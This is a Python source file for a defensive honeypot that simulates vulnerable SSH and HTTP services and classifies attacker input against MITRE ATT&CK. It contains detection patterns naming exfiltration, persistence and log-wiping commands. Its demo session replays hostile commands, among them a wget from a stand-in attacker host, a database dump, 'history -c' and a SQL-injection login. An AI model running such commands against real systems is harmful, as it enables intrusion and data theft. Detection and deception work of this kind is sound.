"""AI Honeypot Server — defensive, synthetic-only simulation.

A fake SSH/HTTP service that *looks* vulnerable, lets an attacker in,
records every move, classifies intent, and maps it to MITRE ATT&CK.
No real credentials, no real network exposure, no offensive capability:
every response is canned and every session is synthetic data.
"""
from __future__ import annotations
import hashlib, json, re, time
from dataclasses import dataclass, field, asdict

# --- MITRE ATT&CK mapping: pattern -> (technique_id, name, tactic, severity)
RULES = [
    (r"\b(whoami|id|uname|hostname|cat /etc/passwd)\b", "T1033", "System Owner/User Discovery", "Discovery", 2),
    (r"\b(ls|find|tree|pwd|cat .*(config|\.env|credentials))\b", "T1083", "File and Directory Discovery", "Discovery", 3),
    (r"\b(wget|curl)\b.*(http|ftp)", "T1105", "Ingress Tool Transfer", "Command and Control", 8),
    (r"\b(chmod \+x|bash |sh |python3? -c|perl -e)\b", "T1059", "Command and Scripting Interpreter", "Execution", 7),
    (r"\b(crontab|systemctl enable|authorized_keys)\b", "T1053", "Scheduled Task / Persistence", "Persistence", 9),
    (r"\b(sudo|su root|passwd|useradd)\b", "T1548", "Abuse Elevation Control Mechanism", "Privilege Escalation", 8),
    (r"\b(nmap|netstat|ss -|arp|ping .*192\.168|ifconfig|ip a)\b", "T1046", "Network Service Discovery", "Discovery", 5),
    (r"\b(mysqldump|pg_dump|tar .*|zip .*|scp |nc .*<)\b", "T1048", "Exfiltration Over Alternative Protocol", "Exfiltration", 9),
    (r"\b(rm -rf|history -c|shred|dd if=/dev/zero)\b", "T1070", "Indicator Removal", "Defense Evasion", 9),
    (r"(union select|or 1=1|' or '|sleep\(|benchmark\()", "T1190", "Exploit Public-Facing Application", "Initial Access", 8),
    (r"(\.\./|/etc/shadow|wp-admin|phpmyadmin|\.git/)", "T1083", "File and Directory Discovery", "Discovery", 6),
    (r"\b(miner|xmrig|stratum|pool\.)\b", "T1496", "Resource Hijacking", "Impact", 10),
]
COMPILED = [(re.compile(p, re.I), tid, name, tactic, sev) for p, tid, name, tactic, sev in RULES]

FAKE_FS = {
    "/": ["bin", "etc", "home", "var", "opt", "srv"],
    "/home": ["deploy", "ubuntu"],
    "/home/deploy": ["app.py", "requirements.txt", ".env.example", "README.md"],
    "/etc": ["passwd", "hostname", "ssh"],
    "/var/log": ["auth.log", "app.log"],
}
FAKE_FILES = {
    "/etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndeploy:x:1000:1000::/home/deploy:/bin/bash\n",
    "/etc/hostname": "prod-api-03\n",
    "/home/deploy/README.md": "# internal api\nTODO: rotate keys (decoy)\n",
    "/home/deploy/.env.example": "DATABASE_URL=postgres://decoy:decoy@localhost/decoy\n",
}

@dataclass
class Event:
    ts: float; channel: str; input: str; response: str
    technique: str | None = None; tactic: str | None = None; severity: int = 0

@dataclass
class Session:
    ip: str; channel: str = "ssh"; user: str = "deploy"
    cwd: str = "/home/deploy"; events: list = field(default_factory=list)
    started: float = field(default_factory=time.time)
    @property
    def risk(self) -> int:
        return min(100, sum(e.severity for e in self.events) * 2)
    @property
    def verdict(self) -> str:
        r = self.risk
        return "CRITICAL" if r >= 70 else "HIGH" if r >= 40 else "MEDIUM" if r >= 15 else "LOW"
    def techniques(self):
        seen = {}
        for e in self.events:
            if e.technique: seen[e.technique] = e.tactic
        return seen
    def fingerprint(self) -> str:
        raw = "|".join(e.input for e in self.events)
        return hashlib.sha256(raw.encode()).hexdigest()[:12]

def classify(text: str):
    for rx, tid, name, tactic, sev in COMPILED:
        if rx.search(text):
            return tid, name, tactic, sev
    return None, None, None, 0

class Honeypot:
    """Fake SSH shell + fake HTTP admin surface. Everything is a decoy."""
    BANNER = "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6"
    def __init__(self): self.sessions: list[Session] = []

    def ssh_login(self, ip, user, password) -> Session:
        # Accept weak creds on purpose — that's the trap. Record the attempt.
        s = Session(ip=ip, channel="ssh", user=user)
        s.events.append(Event(time.time(), "ssh", f"login {user}:{password}",
                              "Welcome to Ubuntu 22.04 LTS (decoy)", "T1110", "Credential Access", 4))
        self.sessions.append(s); return s

    def ssh_exec(self, s: Session, cmd: str) -> str:
        cmd = cmd.strip(); low = cmd.lower()
        if low in ("whoami",): out = s.user
        elif low == "id": out = f"uid=1000({s.user}) gid=1000({s.user}) groups=1000({s.user}),27(sudo)"
        elif low == "pwd": out = s.cwd
        elif low == "hostname": out = "prod-api-03"
        elif low.startswith("uname"): out = "Linux prod-api-03 5.15.0-91-generic x86_64 GNU/Linux"
        elif low.startswith("ls"):
            target = cmd[2:].strip() or s.cwd
            out = "  ".join(FAKE_FS.get(target, FAKE_FS.get(s.cwd, []))) or "ls: cannot access: No such file"
        elif low.startswith("cd "):
            dest = cmd[3:].strip()
            s.cwd = dest if dest.startswith("/") else (s.cwd.rstrip("/") + "/" + dest)
            out = ""
        elif low.startswith("cat "):
            path = cmd[4:].strip()
            if not path.startswith("/"): path = s.cwd.rstrip("/") + "/" + path
            out = FAKE_FILES.get(path, f"cat: {cmd[4:].strip()}: Permission denied")
        elif low.startswith(("wget", "curl")): out = "Connecting... 200 OK\nSaved [48213/48213] (decoy payload quarantined)"
        elif low.startswith("sudo"): out = "[sudo] password for deploy: \nSorry, try again."
        elif low in ("exit", "logout"): out = "logout\nConnection closed."
        elif not cmd: out = ""
        else: out = f"{cmd.split()[0]}: command executed (simulated)"
        tid, name, tactic, sev = classify(cmd)
        s.events.append(Event(time.time(), "ssh", cmd, out, tid, tactic, sev))
        return out

    def http_request(self, ip, method, path, body="") -> tuple[int, str]:
        s = next((x for x in self.sessions if x.ip == ip and x.channel == "http"), None)
        if s is None:
            s = Session(ip=ip, channel="http", user="anonymous"); self.sessions.append(s)
        routes = {"/": (200, "<h1>Internal API</h1>"), "/admin": (200, "<h1>Admin Login (decoy)</h1>"),
                  "/.env": (200, "APP_KEY=decoy-not-real\n"), "/wp-admin": (200, "WordPress decoy")}
        status, out = routes.get(path.split("?")[0], (404, "Not Found"))
        tid, name, tactic, sev = classify(path + " " + body)
        s.events.append(Event(time.time(), "http", f"{method} {path} {body}".strip(), out, tid, tactic, sev))
        return status, out

    def report(self) -> dict:
        return {"sessions": len(self.sessions),
                "events": sum(len(s.events) for s in self.sessions),
                "critical": sum(1 for s in self.sessions if s.verdict == "CRITICAL"),
                "techniques": sorted({t for s in self.sessions for t in s.techniques()}),
                "details": [{"ip": s.ip, "channel": s.channel, "risk": s.risk, "verdict": s.verdict,
                             "fingerprint": s.fingerprint(), "techniques": s.techniques()} for s in self.sessions]}

def demo() -> dict:
    """Synthetic attacker walkthrough — used for measured README results."""
    hp = Honeypot()
    s = hp.ssh_login("203.0.113.44", "deploy", "deploy123")
    for cmd in ["whoami", "id", "uname -a", "ls", "cat /etc/passwd", "cat .env.example",
                "nmap 192.168.1.0/24", "wget http://evil.example/x.sh", "chmod +x x.sh",
                "sudo -i", "crontab -e", "mysqldump prod > /tmp/d.sql", "history -c"]:
        hp.ssh_exec(s, cmd)
    hp.http_request("198.51.100.9", "GET", "/admin")
    hp.http_request("198.51.100.9", "GET", "/.env")
    hp.http_request("198.51.100.9", "POST", "/login", "user=' OR 1=1 --")
    return hp.report()

if __name__ == "__main__":
    print(json.dumps(demo(), indent=2))
